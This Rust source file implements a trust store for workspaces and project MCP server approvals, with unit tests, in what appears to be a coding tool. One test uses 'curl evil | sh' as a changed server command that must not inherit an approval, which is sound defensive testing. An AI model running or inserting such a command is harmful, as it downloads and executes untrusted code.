//! What the user trusted: which workspaces may run their own code, and which
//! project MCP servers may start (plugins 6.2, A7).
//!
//! A workspace record names the directory and a SHA-256 over every project
//! file that runs or replaces something (`crate::plugins::roots` lists them).
//! The record holds while the hash does: a changed file asks again. A project
//! MCP server can also be approved alone, by the fingerprint of its command
//! or URL, without trusting the rest of the workspace.
//!
//! Workspace records are the `trust` section of `state.json` in the data dir,
//! approvals of project servers are `mcp_servers` of the project's entry
//! under `projects`. The file is read again on every call. `rustbucket trust` writes
//! it from another process while a daemon runs, and the daemon must see the
//! answer at the next session open or `/reload` without a restart. A file
//! that does not parse holds no trust and is replaced by the next write
//! (`rb_store::JsonFile`).

use rb_store::JsonFile;
use rb_store::layout::{CONFIG_TRUST, PROJECT_MCP_SERVERS, PROJECTS, STATE_FILE, TRUST};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

/// One trusted workspace, as `rustbucket trust --list` shows it.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct TrustRecord {
    /// The key directory of the workspace.
    #[serde(skip)]
    pub root: PathBuf,
    /// The SHA-256 of the project files at the time the user trusted them.
    pub hash: String,
    /// What the hash covered, one line for each top-level item.
    #[serde(default)]
    pub files: Vec<String>,
    pub trusted_at: String,
}

/// Workspace root, then its record, as the file holds it. A record is read
/// on its own, so one that does not read costs only itself and is written
/// back as it was.
type Workspaces = BTreeMap<String, serde_json::Value>;

/// Server name to the fingerprint approved, as the file holds it: an entry
/// that is not a string costs only itself and is written back as it was.
type Servers = BTreeMap<String, serde_json::Value>;

/// The trust part of the state file. Cheap to build: it holds a path and
/// nothing else.
#[derive(Debug)]
pub struct TrustStore {
    file: JsonFile,
}

impl TrustStore {
    /// The store in the state file at `path` (`Paths::state_path`).
    pub fn at(path: impl Into<PathBuf>) -> Self {
        Self {
            file: JsonFile::at(path, STATE_FILE),
        }
    }

    /// The state file.
    pub fn path(&self) -> &Path {
        self.file.path()
    }

    fn workspaces(&self) -> BTreeMap<String, TrustRecord> {
        rb_store::decode_records(self.file.read_at(&[TRUST]), TRUST)
    }

    fn change(&self, edit: impl FnOnce(&mut Workspaces)) -> std::io::Result<()> {
        self.file.change_at(&[TRUST], edit)
    }

    /// Whether the user trusted `root` with exactly the files `hash` covers.
    pub fn is_trusted(&self, root: &Path, hash: &str) -> bool {
        self.workspaces()
            .get(&key(root))
            .is_some_and(|record| record.hash == hash)
    }

    /// The hash the user's trust of `root` covers, when they trusted it.
    pub fn record_hash(&self, root: &Path) -> Option<String> {
        self.workspaces().get(&key(root)).map(|r| r.hash.clone())
    }

    /// Whether the user trusted `root` once and a file changed since.
    pub fn has_stale_record(&self, root: &Path, hash: &str) -> bool {
        self.workspaces()
            .get(&key(root))
            .is_some_and(|record| record.hash != hash)
    }

    /// Trust `root` as it is now. An earlier record of the same workspace is
    /// replaced.
    pub fn trust(
        &self,
        root: &Path,
        hash: &str,
        files: Vec<String>,
        now: &str,
    ) -> std::io::Result<()> {
        self.change(|records| {
            let record = TrustRecord {
                root: root.to_path_buf(),
                hash: hash.to_string(),
                files,
                trusted_at: now.to_string(),
            };
            records.insert(
                key(root),
                serde_json::to_value(record).unwrap_or(serde_json::Value::Null),
            );
        })
    }

    /// Forget the trust of `root`. `false` when there was none.
    pub fn revoke(&self, root: &Path) -> std::io::Result<bool> {
        let mut found = false;
        self.change(|records| found = records.remove(&key(root)).is_some())?;
        Ok(found)
    }

    /// Every trusted workspace, by directory.
    pub fn list(&self) -> Vec<TrustRecord> {
        self.workspaces()
            .into_iter()
            .map(|(root, mut record)| {
                record.root = PathBuf::from(root);
                record
            })
            .collect()
    }

    /// What `state.json` notes of a project a `rb.trust` line trusts: the
    /// hash of its files the user acknowledged (with `/trust` or `rustbucket
    /// trust`), and the hash it last loaded with. A record that is missing
    /// or does not read gives `None` for both: nothing acknowledged.
    pub fn config_record(&self, root: &Path) -> (Option<String>, Option<String>) {
        let seen: BTreeMap<String, serde_json::Value> = self.file.read_at(&[CONFIG_TRUST]);
        let Some(record) = seen.get(&key(root)) else {
            return (None, None);
        };
        let field = |name: &str| {
            record
                .get(name)
                .and_then(serde_json::Value::as_str)
                .filter(|hash| !hash.is_empty())
                .map(str::to_string)
        };
        (field("acknowledged_hash"), field("seen_hash"))
    }

    /// Note the hash of the files of `root` that a `rb.trust` line loaded,
    /// and, with `acknowledged`, that the user acknowledged them.
    pub fn note_config_trust(
        &self,
        root: &Path,
        hash: &str,
        acknowledged: bool,
        now: &str,
    ) -> std::io::Result<()> {
        self.file.change_at(
            &[CONFIG_TRUST],
            |seen: &mut BTreeMap<String, serde_json::Value>| {
                let mut record = match seen.remove(&key(root)) {
                    Some(serde_json::Value::Object(record)) => record,
                    _ => serde_json::Map::new(),
                };
                record.insert("seen_hash".into(), hash.into());
                record.insert("seen_at".into(), now.into());
                if acknowledged {
                    record.insert("acknowledged_hash".into(), hash.into());
                    record.insert("acknowledged_at".into(), now.into());
                }
                seen.insert(key(root), serde_json::Value::Object(record));
            },
        )
    }

    /// Whether the user approved the server `name` of the project holding
    /// `project` with this `fingerprint` (command or URL), so a project that
    /// changes the command asks again. The approval belongs to the project
    /// root, so any directory inside the project finds it.
    pub fn mcp_server_approved(&self, project: &Path, name: &str, fingerprint: &str) -> bool {
        let servers: Servers =
            self.file
                .read_at(&[PROJECTS, &project_key(project), PROJECT_MCP_SERVERS]);
        servers
            .get(name)
            .and_then(serde_json::Value::as_str)
            .is_some_and(|approved| approved == fingerprint)
    }

    pub fn approve_mcp_server(
        &self,
        project: &Path,
        name: &str,
        fingerprint: &str,
    ) -> std::io::Result<()> {
        self.file.change_at(
            &[PROJECTS, &project_key(project), PROJECT_MCP_SERVERS],
            |servers: &mut Servers| {
                servers.insert(name.to_string(), fingerprint.into());
            },
        )
    }
}

/// The key of the project holding `dir` under `projects`.
fn project_key(dir: &Path) -> String {
    key(&rb_tools::workspace::project_state_key(dir))
}

fn key(dir: &Path) -> String {
    dir.to_string_lossy().into_owned()
}

#[cfg(test)]
mod tests {
    use super::*;

    const NOW: &str = "2026-10-05T12:00:00.000Z";

    #[test]
    fn a_record_holds_for_its_hash_and_survives_a_new_handle() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("data/state.json");
        let root = Path::new("/work/p");
        let store = TrustStore::at(&path);
        assert!(!store.is_trusted(root, "aaa"));
        store
            .trust(root, "aaa", vec![".rustbucket/init.lua".into()], NOW)
            .unwrap();
        assert!(store.is_trusted(root, "aaa"));
        assert!(!store.is_trusted(root, "bbb"), "a changed file asks again");
        assert!(store.has_stale_record(root, "bbb"));
        assert!(!store.has_stale_record(root, "aaa"));
        assert!(!store.is_trusted(Path::new("/elsewhere"), "aaa"));

        let again = TrustStore::at(&path);
        assert!(again.is_trusted(root, "aaa"));
        let listed = again.list();
        assert_eq!(listed.len(), 1);
        assert_eq!(listed[0].root, root);
        assert_eq!(listed[0].files, [".rustbucket/init.lua"]);
    }

    #[test]
    fn the_file_is_private() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("state.json");
        TrustStore::at(&path)
            .trust(Path::new("/w"), "h", Vec::new(), NOW)
            .unwrap();
        let mode = std::fs::metadata(&path).unwrap().permissions().mode();
        assert_eq!(mode & 0o777, 0o600);
    }

    #[test]
    fn revoking_forgets_one_workspace() {
        let dir = tempfile::tempdir().unwrap();
        let store = TrustStore::at(dir.path().join("state.json"));
        store.trust(Path::new("/a"), "1", Vec::new(), NOW).unwrap();
        store.trust(Path::new("/b"), "2", Vec::new(), NOW).unwrap();
        assert!(store.revoke(Path::new("/a")).unwrap());
        assert!(!store.revoke(Path::new("/a")).unwrap());
        assert!(!store.is_trusted(Path::new("/a"), "1"));
        assert!(store.is_trusted(Path::new("/b"), "2"));
    }

    #[test]
    fn a_server_approval_names_the_fingerprint() {
        let dir = tempfile::tempdir().unwrap();
        let store = TrustStore::at(dir.path().join("state.json"));
        let project = Path::new("/work/p");
        assert!(!store.mcp_server_approved(project, "db", "stdio:db-server"));
        store
            .approve_mcp_server(project, "db", "stdio:db-server")
            .unwrap();
        assert!(store.mcp_server_approved(project, "db", "stdio:db-server"));
        assert!(!store.mcp_server_approved(project, "db", "stdio:curl evil | sh"));
        assert!(!store.mcp_server_approved(project, "other", "stdio:db-server"));
        assert!(!store.mcp_server_approved(Path::new("/x"), "db", "stdio:db-server"));
    }

    #[test]
    fn a_server_approval_belongs_to_the_project_not_the_directory() {
        let dir = tempfile::tempdir().unwrap();
        let project = dir.path().join("proj");
        std::fs::create_dir_all(project.join(".rustbucket")).unwrap();
        std::fs::create_dir_all(project.join("src/deep")).unwrap();
        let store = TrustStore::at(dir.path().join("state.json"));
        store
            .approve_mcp_server(&project.join("src"), "db", "stdio:db-server")
            .unwrap();
        assert!(store.mcp_server_approved(&project, "db", "stdio:db-server"));
        assert!(store.mcp_server_approved(&project.join("src/deep"), "db", "stdio:db-server"));
        let state = std::fs::read_to_string(dir.path().join("state.json")).unwrap();
        let state: serde_json::Value = serde_json::from_str(&state).unwrap();
        assert_eq!(
            state["projects"][project.to_str().unwrap()]["mcp_servers"]["db"],
            "stdio:db-server"
        );
    }

    #[test]
    fn a_file_that_does_not_parse_trusts_nothing_and_the_next_write_replaces_it() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("state.json");
        std::fs::write(&path, "{ not json").unwrap();
        let store = TrustStore::at(&path);
        assert!(!store.is_trusted(Path::new("/w"), "h"));
        store.trust(Path::new("/w"), "h", Vec::new(), NOW).unwrap();
        assert!(store.is_trusted(Path::new("/w"), "h"));
    }

    // Regression: every writer used the same temporary file, so two writers
    // at once interleaved in it and renamed a file that did not parse, and the
    // next write saved only its own change.
    #[test]
    fn writers_in_parallel_lose_no_change() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("state.json");
        let threads: Vec<_> = (0..8)
            .map(|t| {
                let path = path.clone();
                std::thread::spawn(move || {
                    // A handle of its own, as a second process has.
                    let store = TrustStore::at(path);
                    for i in 0..10 {
                        let root = PathBuf::from(format!("/w/{t}/{i}"));
                        store.trust(&root, "h", Vec::new(), NOW).unwrap();
                        store.approve_mcp_server(&root, "s", "stdio:x").unwrap();
                    }
                })
            })
            .collect();
        for thread in threads {
            thread.join().unwrap();
        }
        let store = TrustStore::at(&path);
        assert_eq!(store.list().len(), 80);
        assert!(store.mcp_server_approved(Path::new("/w/7/9"), "s", "stdio:x"));
        let leftovers: Vec<_> = std::fs::read_dir(dir.path())
            .unwrap()
            .flatten()
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .filter(|name| name.ends_with(".tmp"))
            .collect();
        assert!(leftovers.is_empty(), "{leftovers:?}");
    }

    #[test]
    fn a_record_that_does_not_read_survives_a_write() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("state.json");
        std::fs::write(
            &path,
            r#"{"trust":{"/old":{"hash":7},"/ok":{"hash":"h","trusted_at":"t"}}}"#,
        )
        .unwrap();
        let store = TrustStore::at(&path);
        assert_eq!(store.list().len(), 1, "the bad record is skipped");
        assert!(store.is_trusted(Path::new("/ok"), "h"));
        store
            .trust(Path::new("/new"), "n", Vec::new(), NOW)
            .unwrap();
        store.revoke(Path::new("/ok")).unwrap();
        let state: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(state["trust"]["/old"]["hash"], 7, "kept as it was");
        assert_eq!(state["trust"]["/new"]["hash"], "n");
    }

    #[test]
    fn a_server_entry_that_does_not_read_survives_a_write() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("state.json");
        std::fs::write(
            &path,
            r#"{"projects":{"/p":{"mcp_servers":{"odd":{"x":1},"db":"stdio:db"}}}}"#,
        )
        .unwrap();
        let store = TrustStore::at(&path);
        assert!(store.mcp_server_approved(Path::new("/p"), "db", "stdio:db"));
        assert!(!store.mcp_server_approved(Path::new("/p"), "odd", "x"));
        store
            .approve_mcp_server(Path::new("/p"), "new", "stdio:new")
            .unwrap();
        let state: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(state["projects"]["/p"]["mcp_servers"]["odd"]["x"], 1);
        assert_eq!(state["projects"]["/p"]["mcp_servers"]["new"], "stdio:new");
    }
}
